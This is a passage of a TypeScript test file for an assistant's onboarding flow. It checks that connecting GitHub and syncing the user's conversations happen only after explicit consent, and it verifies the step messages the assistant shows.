    expect(await s.act('repos.tidy')).toBe(true)
    expect(texts().at(-1)).toBe('For that I need your GitHub: [connect it](/#do=github), I’ll tidy as soon as it’s done.')
    expect(handoff).not.toHaveBeenCalled()
    inner(s).p.githubLogged = true
    await inner(s).githubInPass()
    expect(handoff).toHaveBeenCalledTimes(1)
    expect(texts().at(-1)).toBe('[[win]]**The essentials are in place** ✓ Tell me what you want to do, on any of your projects.')
    // GitHub connected, no yes: the vault is never made, nothing about syncing is said.
    expect(await (s as unknown as { watchSync(): Promise<boolean> }).watchSync()).toBe(false)
    expect(texts().some((t) => /syncing|putting your conversations/i.test(t))).toBe(false)
    // Later, from Settings (/#do=sync): the same step, without its number; then a yes.
    expect(await s.act('sync')).toBe(true)
    expect(texts().at(-1)).toMatch(/^\*\*Keep your conversations\.\*\* I find \*\*340\*\*/)
    expect(await s.act('convs.all')).toBe(true)
    expect(consent).toHaveBeenCalledWith({ mode: 'all' })
    expect(await s.act('sync')).toBe(true)
    expect(texts().at(-1)).toBe('Your conversations are kept ✓ Settings shows where the sync stands, under Conversations.')
  })

  it('nothing to ask: kept already (an install that synced before), no conversation, every project saved; the pass says so and goes on', async () => {
    auth.ready = true
    const kept = { mode: 'all' as const, at: 1, by: 'vault' as const }
    const { it: s, texts, consent } = make({ convStats: async () => ({ ...CONVS, total: 12 }) }, state({ github: { installed: true, logged: true } }), kept)
    await s.welcome(pc)
    await s.act('want.always')
    expect(texts().slice(-4)).toEqual([
      'Got it: we sort out the essentials, then I show you how your agents keep running day and night.',
      '**Step 2 of 3: your conversations.** You already keep them ✓',
      '**Step 3 of 3: your projects.** No project yet: the first one gets its private repository on your GitHub as soon as it’s made.',
      '[[win]]**The essentials are in place** ✓ Tell me what you want to do, on any of your projects.',
    ])
    expect(consent).not.toHaveBeenCalled()
    // No conversation at all (another install): step 2 says nothing, nothing is kept.
    fs.rmSync(path.join(DATA_DIR, 'setup.json'), { force: true })
    const none = make({ convStats: async () => NO_CONVS }, state({ github: { installed: true, logged: true } }))
    await none.it.welcome(pc)
    await none.it.act('want.always')
    expect(none.texts().some((t) => t.includes('Step 2 of 3'))).toBe(false)
    expect(none.consent).not.toHaveBeenCalled()
  })
})
